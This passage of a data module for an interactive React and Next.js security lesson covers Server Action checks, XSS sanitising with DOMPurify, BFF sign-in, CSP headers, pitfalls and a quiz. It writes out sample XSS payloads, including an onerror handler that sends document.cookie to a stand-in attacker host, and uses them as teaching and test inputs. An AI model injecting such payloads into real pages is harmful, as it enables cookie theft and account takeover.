export async function addToCart(raw: unknown) {
  const session = await auth();                       // 1. who is calling?
  if (!session?.user) throw new Error('Unauthorized');
  const { productId, qty } = Input.parse(raw);        // 2. validate every argument
  const product = await db.product.find(productId);   // 3. re-read price and stock on the server
  if (!product) throw new Error('Not found');
  await db.cart.add(session.user.id, product.id, qty, product.price);   // never trust a client price
  return { ok: true };                                // 4. return the minimum; no internal errors
}</code></pre>
      <ul>
        <li><b>Authenticate and authorise inside every action</b> (is this user allowed to change <i>this</i> order?). Checking only in the page or middleware is not enough, since actions can be invoked directly.</li>
        <li><b>Validate</b> with Zod; FormData values are always strings.</li>
        <li><b>CSRF:</b> Next.js uses POST and compares the <code>Origin</code> header with the host for Server Actions, and encrypts closed-over variables. Still use SameSite cookies, and configure <code>allowedOrigins</code> only if you run behind a proxy.</li>
        <li>Do not pass secrets or whole database rows into Client Components as props: they are serialised into the HTML. Use a <b>data access layer</b> that returns small DTOs, and the experimental taint APIs if you want a safety net.</li>
        <li>Add <b>rate limits</b> and logging for sensitive actions (login, payments, password reset).</li>
      </ul>` },
  ],
  terms: [
    ['XSS', 'Cross-site scripting: an attacker\'s JavaScript runs in your page, with your page\'s permissions.'],
    ['Sanitising', 'Removing dangerous tags, attributes and URLs from HTML before rendering it. Use a maintained library such as DOMPurify.'],
    ['dangerouslySetInnerHTML', 'React prop that inserts raw HTML. Bypasses React\'s escaping, so only use it with sanitised input.'],
    ['OIDC', 'OpenID Connect: sign-in layer on OAuth 2.0 that returns an ID token about the user.'],
    ['PKCE', 'Proof Key for Code Exchange: a one-time secret that protects the authorisation code flow for apps that cannot keep a client secret.'],
    ['MSAL', 'Microsoft Authentication Library. <code>@azure/msal-react</code> wraps <code>msal-browser</code> for React and Entra ID sign-in.'],
    ['Auth.js', 'Authentication library for Next.js and other frameworks, with many providers and cookie-based sessions.'],
    ['BFF', 'Backend-for-frontend: a small server that holds tokens and exposes a cookie-session API to your SPA.'],
    ['HttpOnly cookie', 'A cookie JavaScript cannot read. Combine with <code>Secure</code> and <code>SameSite</code>.'],
    ['CSRF', 'Cross-site request forgery: a hostile site makes the user\'s browser send an authenticated request to yours.'],
    ['CORS', 'Browser rule about which origins may read responses from your API. It is not a security control for the server.'],
    ['CSP', 'Content Security Policy: a header limiting where scripts, styles, images and connections may come from.'],
    ['Trusted Types', 'Browser feature that makes dangerous DOM sinks like innerHTML accept only values created through an approved policy.'],
    ['Supply chain attack', 'Compromise through a package or tool you depend on, rather than through your own code.'],
    ['Open redirect', 'A redirect whose destination comes from user input, which can send people to a malicious site.'],
  ],
  links: [
    ['React: dangerouslySetInnerHTML', 'https://react.dev/reference/react-dom/components/common#dangerously-setting-the-inner-html'],
    ['OWASP Top 10', 'https://owasp.org/www-project-top-ten/'],
    ['OWASP XSS prevention cheat sheet', 'https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html'],
    ['DOMPurify', 'https://github.com/cure53/DOMPurify'],
    ['MSAL React', 'https://learn.microsoft.com/entra/identity-platform/tutorial-single-page-app-react-sign-in-prepare-app'],
    ['Auth.js', 'https://authjs.dev/'],
    ['MDN: Content Security Policy', 'https://developer.mozilla.org/docs/Web/HTTP/CSP'],
    ['Next.js: data security', 'https://nextjs.org/docs/app/guides/data-security'],
    ['GitHub Dependabot', 'https://docs.github.com/code-security/dependabot'],
  ],

  arch: [
    {
      id: 'xss', title: 'Untrusted content on its way to the DOM', vb: [360, 480],
      desc: 'User-written content arrives. Most of it is plain text and goes through JSX (escaped). Some is rich HTML and must pass the sanitiser. If the sanitiser step fails open, the attack lands. A CSP is the second wall before the final page.',
      normal: 'Normal day: text is escaped, rich HTML is cleaned, the page stays safe.',
      zones: [{ label: 'Browser', x: 8, y: 76, w: 344, h: 396, tone: 'net' }],
      nodes: [
        { id: 'src', label: 'User content', sub: 'comments, profile', icon: '✍️', x: 180, y: 38, kind: 'source', rate: 1.2,
          info: { what: 'Anything a user (or another system) can write: comments, names, rich-text bios, Markdown, URLs.', breaks: ['Treating "internal" data as trusted: it was user input once'] } },
        { id: 'gate', label: 'Render choice', sub: 'text or HTML?', icon: '🔀', x: 180, y: 118, conc: 6, cap: 10,
          info: { what: 'Your code decides how to render each value: as text (JSX) or as HTML (dangerouslySetInnerHTML).', how: ['Default to text'], breaks: ['A "temporary" raw-HTML shortcut that stays for years'] } },
        { id: 'jsx', label: 'JSX text', sub: '{value} escaped', icon: '🔤', x: 90, y: 200, conc: 6, cap: 12,
          info: { what: 'React makes a text node. <code>&lt;script&gt;</code> shows as text.', how: ['Safe by default'] } },
        { id: 'san', label: 'Sanitiser', sub: 'DOMPurify', icon: '🧼', x: 270, y: 200, kind: 'sec', conc: 4, cap: 8,
          info: { what: 'Parses the HTML and keeps only an allowlist of tags and attributes. Removes <code>onerror</code>, <code>javascript:</code> and scripts.', how: ['Run at render time', 'Keep the library updated: bypasses are found and fixed regularly'], breaks: ['Custom regex "sanitisers"', 'Allowing <code>style</code> or <code>iframe</code> without thought'] } },
        { id: 'dom', label: 'DOM', sub: 'page content', icon: '🖥️', x: 180, y: 290, conc: 8, cap: 20,
          info: { what: 'The live page. Anything here that can execute is a problem.' } },
        { id: 'csp', label: 'CSP', sub: 'script-src self', icon: '🧱', x: 180, y: 360, kind: 'sec', conc: 8, cap: 20,
          info: { what: 'Browser-enforced policy. Injected inline scripts and foreign script hosts are blocked even if markup slipped through.', how: ['Start in report-only mode'] } },
        { id: 'page', label: 'Safe page', sub: 'user is fine', icon: '✅', x: 90, y: 435, kind: 'store', conc: 8, cap: 20,
          info: { what: 'The outcome you want: content shown, nothing executed.' } },
        { id: 'xss', label: 'XSS lands', sub: 'attacker script', icon: '☠️', x: 290, y: 435, kind: 'dlq', queue: true, qmax: 20,
          info: { what: 'Attacker code runs: tokens stolen, actions performed as the user, the page defaced.', breaks: ['Missing sanitiser, bypass, or user-controlled URL'] } },
      ],
      links: [
        { from: 'src', to: 'gate', label: 'value' },
        { from: 'gate', to: 'jsx', w: 3, label: 'as text' },
        { from: 'gate', to: 'san', w: 1, label: 'as HTML' },
        { from: 'jsx', to: 'dom' },
        { from: 'san', to: 'dom' },
        { from: 'dom', to: 'csp' },
        { from: 'csp', to: 'page' },
        { from: 'gate', to: 'xss', fail: true, label: 'unsafe', via: [[340, 118], [340, 435]] },
      ],
      scenarios: [
        { id: 'nosan', label: 'Sanitiser missing', down: ['san'], desc: '<b>The raw-HTML path has no working sanitiser.</b> Rich-HTML items bounce back to the render choice and follow the <b>unsafe path</b> (red): in real life that is raw HTML reaching the DOM. The text path stays safe. Fix: always sanitise before <code>dangerouslySetInnerHTML</code>.' },
        { id: 'nocsp', label: 'CSP missing', down: ['csp'], desc: '<b>No second wall.</b> Here the CSP stop is missing, so everything reaching the DOM ends in the red bucket: nothing but your sanitising stands between content and execution. Add a strict CSP as defence in depth.' },
        { id: 'flood', label: 'Comment flood ×4', load: 4, desc: 'A burst of user content. Escaping and sanitising are cheap, but sanitising big HTML on the main thread can cost milliseconds each: sanitise once and cache, not on every render.' },
      ],
    },
    {
      id: 'bff', title: 'Sign-in with a BFF: tokens stay on the server', vb: [360, 480],
      desc: 'The browser holds only a session cookie. The BFF holds the tokens, refreshes them with the identity provider, and calls the API with a Bearer token. Break each part to see the effect.',
      normal: 'Normal day: cookie in, Bearer token out, data returns. Occasionally the BFF refreshes a token.',
      zones: [{ label: 'Your server side', x: 8, y: 90, w: 344, h: 300, tone: 'sec' }],
      nodes: [
        { id: 'spa', label: 'React SPA', sub: 'cookie only', icon: '⚛️', x: 180, y: 38, kind: 'source', rate: 1.3,
          info: { what: 'The browser app. It never sees an access token. Every request carries the HttpOnly session cookie.', how: ['<code>fetch(\'/api/orders\', { credentials: \'include\' })</code>'], breaks: ['Missing SameSite or CSRF header on POSTs'] } },
        { id: 'bff', label: 'BFF', sub: 'session + proxy', icon: '🧩', x: 180, y: 130, retries: 2, retryDelay: 0.8, conc: 8, cap: 12,
          info: { what: 'Small server (Function, Container App, Next.js route) that owns the OIDC session.', how: ['Validates the cookie', 'Attaches <code>Authorization: Bearer</code>', 'Refreshes tokens when they expire'], cost: 'A small Container App or Function: usually a few dollars a month.', breaks: ['Becoming a place where authorisation logic is duplicated: keep the API as the authority'] } },
        { id: 'idp', label: 'Entra ID', sub: 'OIDC provider', icon: '🔑', x: 290, y: 225, kind: 'ext', conc: 4, cap: 6,
          info: { what: 'Identity provider: login page, tokens, MFA, conditional access.', breaks: ['Slow or unavailable: new logins and refreshes fail, existing sessions with valid tokens continue'] } },
        { id: 'api', label: 'Orders API', sub: 'validates JWT', icon: '🔌', x: 90, y: 225, conc: 6, cap: 9,
          info: { what: 'Validates the token signature, issuer, audience, expiry and scope or role on every call.', how: ['Never trusts the front end', 'Returns 401 (no/expired token) or 403 (not allowed)'], breaks: ['Checking only "token is present"'] } },
        { id: 'db', label: 'Database', sub: 'orders', icon: '🗄️', x: 90, y: 315, kind: 'store', conc: 8, cap: 20,
          info: { what: 'The data. Row-level checks (this user, this tenant) happen here or in the API.' } },
        { id: 'err', label: 'Sign-in page', sub: 'session ended', icon: '🔐', x: 270, y: 420, kind: 'dlq', queue: true, qmax: 20,
          info: { what: 'Where users land when the session cannot be served: they sign in again. Better than a blank page.' } },
      ],
      links: [
        { from: 'spa', to: 'bff', sync: true, label: 'cookie' },
        { from: 'bff', to: 'api', sync: true, w: 6, label: 'Bearer', at: 0.45 },
        { from: 'bff', to: 'idp', w: 1, label: 'refresh', at: 0.45 },
        { from: 'api', to: 'db', sync: true },
        { from: 'spa', to: 'err', fail: true, label: '401 / 5xx', via: [[345, 38], [345, 420]] },
      ],
      scenarios: [
        { id: 'idpdown', label: 'Identity provider down', down: ['idp'], desc: '<b>Entra ID unreachable.</b> Refreshes fail and those requests drop to the sign-in page, but requests that use a still-valid token keep working. Keep token lifetimes sensible and show a friendly error.' },
        { id: 'apidown', label: 'API down', down: ['api'], desc: '<b>The API is down.</b> The BFF retries (amber), then the failure travels back to the browser, which shows an error (red, via the fail link). Tokens and cookies are unaffected.' },
        { id: 'bffdown', label: 'BFF down', down: ['bff'], desc: '<b>The BFF is down.</b> Nothing reaches the API at all; the SPA shows the sign-in/error page. The BFF is a single point of failure: run at least two instances.' },
        { id: 'spike', label: 'Users ×4', load: 4, desc: '<b>Traffic spike.</b> The BFF is a thin proxy and scales horizontally; the API and DB behind it are the likely bottleneck.' },
      ],
    },
  ],

  flows: [
    {
      title: 'How a malicious comment is stopped', diagram: 'xss',
      steps: [
        { t: 'An attacker posts a comment', links: ['src>gate'], d: '<p>The comment is <code>Nice! &lt;img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)"&gt;</code>. The server stores it as is.</p>', warn: 'Do not rely on the server having "cleaned" it. Different clients render the same data in different ways.' },
        { t: 'Default path: render as text', links: ['gate>jsx', 'jsx>dom'], d: '<p>If you write <code>&lt;p&gt;{comment.body}&lt;/p&gt;</code>, React creates a text node. The page shows the literal characters, and the image tag never exists.</p>', tip: 'This is the path 95% of your values should take.' },
        { t: 'Rich text path: sanitise first', links: ['gate>san', 'san>dom'], d: '<p>If you must render HTML, DOMPurify removes the <code>onerror</code> attribute (and scripts, <code>javascript:</code> URLs, and so on) before the string reaches <code>dangerouslySetInnerHTML</code>.</p>' },
        { t: 'The CSP catches what slips through', links: ['dom>csp', 'csp>page'], d: '<p>If a bypass is ever found in the sanitiser, a strict <code>script-src</code> still refuses inline handlers and foreign script hosts, and <code>connect-src</code> refuses calls to <code>evil.example</code>.</p>' },
        { t: 'When all else fails: the unsafe path', links: ['gate>xss'], d: '<p>Without the sanitiser or CSP, the script runs with full page permissions. That is why you want two walls.</p>' },
      ],
    },
    {
      title: 'Sign in and call the API (code flow + BFF)', diagram: 'bff',
      steps: [
        { t: 'User opens the app, no session', links: ['spa>bff'], d: '<p>The SPA asks the BFF for <code>/me</code>. No cookie, so the BFF answers <b>401</b> and the SPA redirects the browser to <code>/login</code> on the BFF.</p>' },
        { t: 'BFF redirects to the identity provider', links: ['bff>idp'], d: '<p>The BFF creates a <b>state</b> and a PKCE <b>code verifier</b>, stores them in a short-lived cookie, and redirects to the authorize URL with the <b>code challenge</b>.</p>' },
        { t: 'User signs in (password, MFA)', nodes: ['idp'], d: '<p>Entra ID shows its own login page. Your app never sees the password.</p>' },
        { t: 'Code comes back, tokens are exchanged', links: ['bff>idp'], d: '<p>The browser returns to <code>/callback?code=...&amp;state=...</code>. The BFF checks <code>state</code>, then exchanges <code>code + verifier</code> for ID, access and refresh tokens, server to server. It stores them server-side and sets <code>Set-Cookie: sid=...; HttpOnly; Secure; SameSite=Lax</code>.</p>', tip: 'Validate the ID token\'s issuer, audience, expiry and nonce.' },
        { t: 'SPA calls the API with the cookie', links: ['spa>bff'], d: '<p><code>fetch(\'/api/orders\', { credentials: \'include\' })</code>. The browser attaches the cookie automatically.</p>' },
        { t: 'BFF forwards with a Bearer token', links: ['bff>api', 'api>db'], d: '<p>The BFF looks up the session, refreshes the access token if it is near expiry, and calls the API with <code>Authorization: Bearer ...</code>. The API validates the JWT and checks that this user may see these rows.</p>', warn: 'The API must authorise on its own. The BFF only authenticates.' },
        { t: 'Failure: 401 or provider outage', links: ['spa>err'], d: '<p>If the refresh token is rejected (revoked, expired), the BFF clears the session and the SPA sends the user to sign in again.</p>' },
      ],
    },
  ],

  playground: [
    {
      title: 'Text vs innerHTML vs sanitised HTML',
      desc: 'The same hostile comment rendered three ways. The payload tries to run <code>console.log</code> through an <code>onerror</code> handler. Only the raw HTML box runs it. The mini sanitiser here is only for teaching; use DOMPurify in real code.',
      try: ['Watch the Console after loading: only the "raw HTML" box logs "XSS ran!".', 'Edit the comment to include a harmless <b>bold</b> tag: text shows tags, sanitised keeps b.', 'Add <i>&lt;a href="javascript:alert(1)"&gt;</i> and see the sanitiser strip the href.', 'Think: which of the three would you ship?'],
      code: `const { useState } = React;

const ALLOW = ['B', 'I', 'EM', 'STRONG', 'P', 'BR', 'A'];
function sanitize(html) {
  const doc = new DOMParser().parseFromString(html, 'text/html');
  const walk = (node) => {
    [...node.children].forEach(el => {
      if (!ALLOW.includes(el.tagName)) { el.remove(); return; }
      [...el.attributes].forEach(a => {
        const bad = a.name.startsWith('on') || (a.name === 'href' && !/^https?:/i.test(a.value));
        if (bad || a.name !== 'href') el.removeAttribute(a.name);
      });
      walk(el);
    });
  };
  walk(doc.body);
  return doc.body.innerHTML;
}

function App() {
  const [c, setC] = useState('Nice <b>post</b>! <img src=x onerror="console.log(\\'XSS ran!\\')"> <a href="javascript:alert(1)">click</a>');
  const box = { border: '1px solid #999', padding: 8, margin: '6px 0', borderRadius: 6 };
  return (
    <div style={{ fontFamily: 'sans-serif', fontSize: 14 }}>
      <textarea rows={3} style={{ width: '100%' }} value={c} onChange={e => setC(e.target.value)} />
      <div style={box}><b>1. JSX text (safe)</b><div>{c}</div></div>
      <div style={box}><b>2. Raw HTML (dangerous)</b>
        <div dangerouslySetInnerHTML={{ __html: c }} /></div>
      <div style={box}><b>3. Sanitised HTML</b>
        <div dangerouslySetInnerHTML={{ __html: sanitize(c) }} /></div>
    </div>
  );
}`,
    },
    {
      title: 'Safe links: protocol allowlist and open redirects',
      desc: 'Type a URL and see whether it is allowed, plus a check for post-login <code>next</code> redirects. This is the logic from the Read section.',
      try: ['Try javascript:alert(1), data:text/html,hi and JAVASCRIPT:alert(1).', 'Try https://example.com and mailto:a@b.com.', 'In the redirect box try //evil.example and /orders/12.', 'Add an allowlist of paths to the redirect check.'],
      code: `const { useState } = React;

const ALLOWED = ['http:', 'https:', 'mailto:'];
function safeUrl(input) {
  try {
    const u = new URL(input, 'https://app.contoso.example');
    return ALLOWED.includes(u.protocol) ? u.href : null;
  } catch (e) { return null; }
}
function safeNext(p) {
  return typeof p === 'string' && p.startsWith('/') && !p.startsWith('//') && !p.includes('\\\\') ? p : '/';
}

function App() {
  const [url, setUrl] = useState('javascript:alert(1)');
  const [next, setNext] = useState('//evil.example/login');
  const ok = safeUrl(url);
  return (
    <div style={{ fontFamily: 'sans-serif', fontSize: 14, display: 'grid', gap: 12 }}>
      <label>Profile website<br />
        <input style={{ width: '100%' }} value={url} onChange={e => setUrl(e.target.value)} /></label>
      <div>Result: {ok ? <span style={{ color: 'green' }}>allowed, href = {ok}</span> : <span style={{ color: '#b00020' }}>blocked, rendering "#"</span>}</div>
      <label>?next= after login<br />
        <input style={{ width: '100%' }} value={next} onChange={e => setNext(e.target.value)} /></label>
      <div>Navigate to: <b>{safeNext(next)}</b></div>
    </div>
  );
}`,
    },
    {
      title: 'In-memory token with silent refresh',
      desc: 'A tiny auth helper keeps the token in a variable (not localStorage), refreshes it when it is about to expire, and retries once on a 401. Tokens here last only 6 seconds so you can watch refreshes.',
      try: ['Click "Call API" repeatedly: the log shows refresh events about every 6 seconds.', 'Click "Expire token now" then call the API: it gets 401, refreshes and retries.', 'Check: nothing is stored in localStorage (look at your code).', 'Change the lifetime to 3000 ms.'],
      code: `const { useState, useRef } = React;

const sleep = ms => new Promise(r => setTimeout(r, ms));

function makeAuth() {
  let token = null, exp = 0, n = 0;
  async function refresh() {
    await sleep(300);                 // pretend: call the identity provider
    n += 1; token = 'tok-' + n; exp = Date.now() + 6000;
    return token;
  }
  return {
    async get() { return token && Date.now() < exp - 1000 ? token : refresh(); },
    refresh,
    expireNow() { exp = 0; token = 'stale'; },
  };
}

async function fakeApi(tok) {
  await sleep(200);
  return tok.startsWith('stale') ? { status: 401 } : { status: 200, body: 'orders for ' + tok };
}

function App() {
  const auth = useRef(null);
  if (!auth.current) auth.current = makeAuth();
  const [log, setLog] = useState([]);
  const add = m => setLog(l => [m, ...l].slice(0, 8));

  async function call() {
    let t = await auth.current.get();
    let r = await fakeApi(t);
    if (r.status === 401) { add('401, refreshing...'); t = await auth.current.refresh(); r = await fakeApi(t); }
    add(r.status + ' ' + (r.body || ''));
  }
  return (
    <div style={{ fontFamily: 'sans-serif', fontSize: 14 }}>
      <button onClick={call}>Call API</button>{' '}
      <button onClick={() => auth.current.expireNow()}>Expire token now</button>
      <ul>{log.map((l, i) => <li key={i}>{l}</li>)}</ul>
    </div>
  );
}`,
    },
  ],

  options: {
    intro: 'Where should the browser app keep its login? Compare the realistic patterns for React apps.',
    cols: ['', 'MSAL / SPA tokens in browser', 'BFF + HttpOnly cookie', 'Auth.js in Next.js', 'Static Web Apps built-in auth'],
    rows: [
      ['How it works', 'SPA runs code flow with PKCE, holds tokens (memory/session storage)', 'Server runs the flow and keeps tokens, browser gets a cookie', 'Server-side session in an encrypted cookie; tokens stay on server', 'Platform handles sign-in, gives a cookie and <code>/.auth/me</code>'],
      ['Token visible to JS?', 'Yes', 'No', 'No (by default)', 'No'],
      ['Extra server needed?', 'No', 'Yes (small)', 'Yes (it is your Next.js server)', 'No (platform feature)'],
      ['Calling APIs with Entra access tokens', 'Direct, simple', 'Via BFF', 'Via server code', 'Limited; use the Functions API on the same site'],
      ['CSRF to consider?', 'No (Bearer header)', 'Yes (cookie)', 'Yes (cookie)', 'Yes (cookie)'],
      ['Good for', 'Internal dashboards, quick start', 'Higher security, first-party apps', 'Next.js sites, many providers', 'Simple role-based sites on Azure'],
    ],
    best: [
      { name: 'MSAL in the SPA', when: 'Internal apps on Entra ID that call a protected API directly, with strong CSP and short token lifetimes.' },
      { name: 'BFF + cookie', when: 'Customer-facing or sensitive apps where you want tokens out of the browser.' },
      { name: 'Auth.js', when: 'Next.js apps, social logins, or when you want sessions on the server.' },
      { name: 'SWA built-in auth', when: 'A small Azure Static Web Apps site with a few roles and a Functions API.' },
    ],
  },
  decide: {
    title: 'How should this React app handle sign-in?', start: 'q1',
    nodes: {
      q1: { q: 'Is the app built with Next.js (or another server framework)?', a: [['Yes', 'rAuthjs'], ['No, a Vite SPA', 'q2']] },
      q2: { q: 'Is it hosted on Azure Static Web Apps and are simple roles enough?', a: [['Yes', 'rSwa'], ['No', 'q3']] },
      q3: { q: 'Is the data sensitive (money, health, personal data) or is the app public-facing?', a: [['Yes', 'rBff'], ['No, internal tool', 'rMsal']] },
      rAuthjs: { r: 'Auth.js (or your framework\'s auth)', why: 'Server-side sessions in HttpOnly cookies; read the session in Server Components and actions.' },
      rSwa: { r: 'Static Web Apps built-in auth', why: 'Zero auth code; use <code>routes</code> with <code>allowedRoles</code> and <code>/.auth/me</code>.' },
      rBff: { r: 'SPA + BFF with cookie session', why: 'Keeps tokens away from browser JavaScript; adds one small server.' },
      rMsal: { r: 'SPA with MSAL React', why: 'Fast to build, direct API calls. Pair it with a strict CSP and short lifetimes.' },
    },
  },

  build: {
    intro: 'Harden a small React app step by step: a safe HTML renderer, a URL guard, a strict CSP, Entra sign-in with MSAL, and automatic dependency checks.',
    arch: 'Vite React app + DOMPurify + MSAL React + security headers + Dependabot and <code>npm audit</code> in CI.',
    steps: [
      { t: 'Install the security helpers', d: 'DOMPurify for HTML, MSAL for sign-in.',
        shell: 'npm install dompurify @azure/msal-browser @azure/msal-react\nnpm install -D @types/dompurify vitest' },
      { t: 'A safe rich-text component and URL guard', d: 'One place in the codebase that is allowed to use dangerouslySetInnerHTML.',
        code: '// src/safe.tsx\nimport DOMPurify from \'dompurify\';\nimport { useMemo } from \'react\';\n\nexport function RichText({ html }: { html: string }) {\n  const clean = useMemo(() => DOMPurify.sanitize(html), [html]);\n  return <div dangerouslySetInnerHTML={{ __html: clean }} />;\n}\n\nconst ALLOWED = [\'http:\', \'https:\', \'mailto:\'];\nexport function safeUrl(input: string): string {\n  try {\n    const u = new URL(input, window.location.origin);\n    return ALLOWED.includes(u.protocol) ? u.href : \'#\';\n  } catch { return \'#\'; }\n}' },
      { t: 'Lint against raw HTML elsewhere', d: 'ESLint can warn whenever someone uses dangerouslySetInnerHTML outside the safe file.',
        config: '// eslint.config.js (add)\n{\n  files: [\'src/**/*.{ts,tsx}\'],\n  ignores: [\'src/safe.tsx\'],\n  rules: {\n    \'react/no-danger\': \'error\',\n  },\n}\n// requires eslint-plugin-react' },
      { t: 'Set strict security headers', d: 'For Azure Static Web Apps these go in staticwebapp.config.json (use the same values on other hosts).',
        config: '{\n  "globalHeaders": {\n    "Content-Security-Policy": "default-src \'self\'; script-src \'self\'; style-src \'self\' \'unsafe-inline\'; img-src \'self\' data: https:; connect-src \'self\' https://login.microsoftonline.com https://api.contoso.example; frame-ancestors \'none\'; base-uri \'self\'; object-src \'none\'",\n    "X-Content-Type-Options": "nosniff",\n    "Referrer-Policy": "strict-origin-when-cross-origin",\n    "Permissions-Policy": "camera=(), microphone=(), geolocation=()"\n  }\n}' },
      { t: 'Sign in with MSAL React', d: 'Register a "Single-page application" in Entra ID with redirect URI <code>http://localhost:5173</code>. Put IDs in <code>.env</code>: they are public values, not secrets.',
        code: '// src/auth.ts\nimport { PublicClientApplication } from \'@azure/msal-browser\';\nexport const msal = new PublicClientApplication({\n  auth: {\n    clientId: import.meta.env.VITE_AAD_CLIENT_ID,\n    authority: \'https://login.microsoftonline.com/\' + import.meta.env.VITE_AAD_TENANT_ID,\n    redirectUri: window.location.origin,\n  },\n  cache: { cacheLocation: \'sessionStorage\' },\n});\n\n// src/main.tsx\nimport { MsalProvider } from \'@azure/msal-react\';\nawait msal.initialize();\ncreateRoot(document.getElementById(\'root\')!).render(\n  <MsalProvider instance={msal}><App /></MsalProvider>\n);\n\n// src/Gate.tsx\nimport { AuthenticatedTemplate, UnauthenticatedTemplate, useMsal } from \'@azure/msal-react\';\nexport function Gate({ children }: { children: React.ReactNode }) {\n  const { instance } = useMsal();\n  return (<>\n    <AuthenticatedTemplate>{children}</AuthenticatedTemplate>\n    <UnauthenticatedTemplate>\n      <button onClick={() => instance.loginRedirect({ scopes: [\'openid\', \'profile\'] })}>Sign in</button>\n    </UnauthenticatedTemplate>\n  </>);\n}' },
      { t: 'Automate dependency hygiene', d: 'Dependabot weekly PRs plus an audit step that fails the build on high-severity production issues.',
        config: '# .github/dependabot.yml\nversion: 2\nupdates:\n  - package-ecosystem: npm\n    directory: /\n    schedule: { interval: weekly }\n    groups:\n      minor-and-patch:\n        update-types: [minor, patch]\n\n# in your CI workflow\n#   - run: npm ci\n#   - run: npm audit --omit=dev --audit-level=high' },
      { t: 'Test the sanitiser', d: 'A regression test that proves hostile input is cleaned.',
        test: '// src/safe.test.tsx\nimport { render } from \'@testing-library/react\';\nimport { it, expect } from \'vitest\';\nimport { RichText, safeUrl } from \'./safe\';\n\nit(\'removes inline handlers\', () => {\n  const { container } = render(<RichText html={\'<img src=x onerror="alert(1)"><b>ok</b>\'} />);\n  expect(container.innerHTML).not.toContain(\'onerror\');\n  expect(container.querySelector(\'b\')).not.toBeNull();\n});\n\nit(\'blocks javascript: urls\', () => {\n  expect(safeUrl(\'javascript:alert(1)\')).toBe(\'#\');\n  expect(safeUrl(\'https://example.com\')).toBe(\'https://example.com/\');\n});' },
    ],
    verify: [
      'Pasting <code>&lt;img src=x onerror=alert(1)&gt;</code> into any user-content field never shows an alert.',
      'DevTools Network tab shows the CSP header, and the Console shows no CSP violations in normal use.',
      'Sign-in works, and the Application tab shows no access token in localStorage.',
      '<code>npm run build</code> output contains no secret strings (search <code>dist/</code> for your API key prefix).',
    ],
  },

  pitfalls: [
    { t: 'dangerouslySetInnerHTML with unsanitised data', symptom: 'A user\'s comment pops an alert or sends cookies elsewhere.', cause: 'HTML from an API, CMS or Markdown renderer was inserted directly.', fix: 'DOMPurify at render time, one wrapper component, and a lint rule banning other uses.' },
    { t: 'User-supplied href', symptom: 'Clicking a profile link runs script.', cause: '<code>javascript:</code> or <code>data:</code> URLs accepted.', fix: 'Parse with <code>new URL</code> and allow only http, https and mailto.' },
    { t: 'Tokens in localStorage', symptom: 'After any XSS (or a rogue npm package), accounts are taken over for days.', cause: 'Long-lived tokens in storage readable by every script.', fix: 'BFF with HttpOnly cookies, or in-memory short-lived tokens with silent refresh; fix XSS first.' },
    { t: 'Secret in a VITE_ or NEXT_PUBLIC_ variable', symptom: 'A scanner finds your payment secret key in the public JS.', cause: 'The prefix exposes the value to the browser.', fix: 'Keep it on the server, rotate the key, and add a check that fails the build on known key patterns.' },
    { t: 'Authorisation only in the UI', symptom: 'A normal user changes the URL or calls the API and sees admin data.', cause: 'Route guards hide pages but the API does not check roles.', fix: 'Check roles/scopes and ownership in the API and in every Server Action.' },
    { t: 'CORS wildcard with credentials', symptom: 'Any website can read authenticated responses.', cause: 'Reflecting the Origin header, or <code>*</code> with cookies.', fix: 'Allowlist exact origins; do not enable credentials unless needed.' },
    { t: 'Server Action without checks', symptom: 'A user changes someone else\'s order or sets their own price.', cause: 'Assumed the form was the only caller.', fix: 'Authenticate, authorise, validate with Zod, and recompute price/stock on the server.' },
    { t: 'Ignoring audit and update PRs', symptom: 'A known critical vulnerability sits in production for months.', cause: 'Dependabot noise ignored, no owner.', fix: 'Group updates, auto-merge safe patches after tests, assign an owner, and alert on high severity.' },
    { t: 'Open redirect after login', symptom: 'Phishing emails with your real domain bounce users to a fake page.', cause: '<code>?next=</code> passed to navigate unchecked.', fix: 'Accept only same-site relative paths.' },
  ],

  checklist: [
    'No <code>dangerouslySetInnerHTML</code> outside one sanitising wrapper; DOMPurify is up to date.',
    'All user-supplied URLs pass a protocol allowlist; redirects accept only same-site paths.',
    'Authentication uses OIDC Authorization Code + PKCE through MSAL, Auth.js or a BFF; no home-made login.',
    'Tokens are not kept in localStorage for sensitive apps; cookies are HttpOnly, Secure and SameSite.',
    'The API validates tokens (issuer, audience, expiry, scope) and enforces authorisation on every call and Server Action.',
    'Strict CSP and other security headers are set in production and tested in report-only mode first.',
    'No secrets in <code>VITE_*</code> / <code>NEXT_PUBLIC_*</code> variables, source maps or the repository; secret scanning is on.',
    'CORS allows only exact origins; state changes never use GET; CSRF defences exist for cookie auth.',
    'Lock file committed, <code>npm ci</code> in CI, <code>npm audit</code> and Dependabot/Renovate enabled with an owner.',
    'Server Action inputs are validated with a schema; prices and permissions are recomputed on the server.',
  ],
  quiz: [
    { q: 'Which JSX line is safe against XSS by default?', a: ['<code>&lt;div dangerouslySetInnerHTML={{__html: c}} /&gt;</code>', '<code>&lt;p&gt;{comment}&lt;/p&gt;</code>', '<code>&lt;a href={userUrl}&gt;</code>', '<code>el.innerHTML = c</code>'], c: 1, why: 'React renders {value} as a text node, so markup is shown, not executed.' },
    { q: 'What is the right way to check a user-provided link before using it as href?', a: ['Reject strings containing "javascript"', 'Parse with URL and allow only http, https, mailto', 'Encode with encodeURIComponent', 'Trust it if it came from your database'], c: 1, why: 'Use an allowlist of protocols; blocklists are easy to bypass.' },
    { q: 'Which OAuth flow is recommended for browser apps?', a: ['Implicit', 'Resource owner password', 'Authorization Code with PKCE', 'Client credentials'], c: 2, why: 'Code + PKCE is the current best practice; implicit is deprecated.' },
    { q: 'What does the BFF pattern change?', a: ['Tokens stay on the server; the browser has an HttpOnly cookie', 'It removes the need for HTTPS', 'It makes CORS unnecessary for all APIs', 'It stores tokens in localStorage safely'], c: 0, why: 'Browser JavaScript never sees the tokens, so XSS cannot steal them (though CSRF defences are then needed).' },
    { q: 'You named a variable VITE_PAYMENT_SECRET. What happens?', a: ['It is server-only', 'It is embedded in the public bundle', 'Vite encrypts it', 'It is only visible in development'], c: 1, why: 'VITE_ variables are inlined at build time and visible to everyone.' },
    { q: 'Why must a Server Action check the user even if the page already did?', a: ['It is faster', 'Server Actions are public endpoints that can be called directly', 'React requires it', 'The page check is always wrong'], c: 1, why: 'Anyone can send a request to the action endpoint without using your UI.' },
    { q: 'Which statement about CORS is true?', a: ['It stops CSRF', 'It controls which origins can read responses in the browser', 'It encrypts traffic', 'It replaces authentication'], c: 1, why: 'CORS is a read-permission rule in browsers, not a server security control.' },
  ],
